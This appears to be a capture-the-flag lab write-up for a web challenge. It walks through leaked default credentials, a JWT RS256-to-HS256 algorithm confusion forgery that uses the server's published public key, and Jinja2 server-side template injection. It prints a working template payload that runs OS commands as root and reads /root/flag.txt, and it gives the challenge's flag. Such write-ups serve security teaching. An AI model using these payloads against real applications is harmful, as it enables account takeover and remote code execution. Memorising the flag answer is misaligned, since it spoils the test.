# Chimera Console — Operation Chimera, Ops Console privesc

## Category
Web

## Summary
Cortex Dynamics' internal ops console issues RS256 JWT session cookies but
also publishes its RSA public key at `/pubkey.pem`. The server's JWT
verification doesn't pin the algorithm to the key type, so a classic
RS256→HS256 *alg confusion* attack lets an authenticated low-privilege user
(`analyst`/`analyst`, leaked) forge a token with an elevated role by
HMAC-signing it using the public key's raw bytes as the secret. The real
gate on the hidden diagnostics panel checks for `role == "admin"` (not the
`"administrator"` string shown in the analyst-facing error message — a
decoy that looks like the real check but isn't). Once in, the diagnostics
panel renders analyst-supplied text through Jinja2 with no sandboxing —
classic SSTI — giving RCE as root, from which the flag at `/root/flag.txt`
is read directly.

## Steps
1. `POST /login` with `analyst`/`analyst` → receive a `session` cookie that
   is a JWT: header `{"alg": "RS256", "typ": "JWT"}`, payload
   `{"sub": "analyst", "role": "analyst"}`.
2. `GET /pubkey.pem` → the server's RSA public key, published "for
   client-side verification".
3. Re-sign the JWT as `HS256`, keying the HMAC with the raw PEM bytes, and
   change `role` to `admin` (trying `administrator` first gets a `403` —
   the backend's real admin check uses the shorter string). This is the
   standard alg-confusion forgery: if the server's verifier is handed the
   RSA public key and doesn't enforce that `alg` matches a key type, it
   accepts an HMAC signature computed with that same key material.
4. `GET /console` with the forged cookie → `200 OK`, "Administrator
   Console" — a `diag` textarea described as a "Diagnostics template
   renderer... rendered with the ops context."
5. Confirm SSTI: `POST /console` with `diag={{7*7}}` → output `49`.
6. Escalate to RCE via the classic Jinja2 `self.__init__.__globals__`
   builtins pivot:
   ```
   {{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
   ```
   → `uid=0(root) gid=0(root) groups=0(root)`.
7. `ls -la /root` via the same RCE reveals `flag.txt` (mode `-r--------`,
   root-owned). `cat /root/flag.txt` via RCE (running as root) reads it.

## Reproduce
```bash
python3 "vLAB/Web/Chimera Console/solve.py" 172.17.2.19
```

## Flag
`vLAB{web-extreme-console_28275c1e3563}`
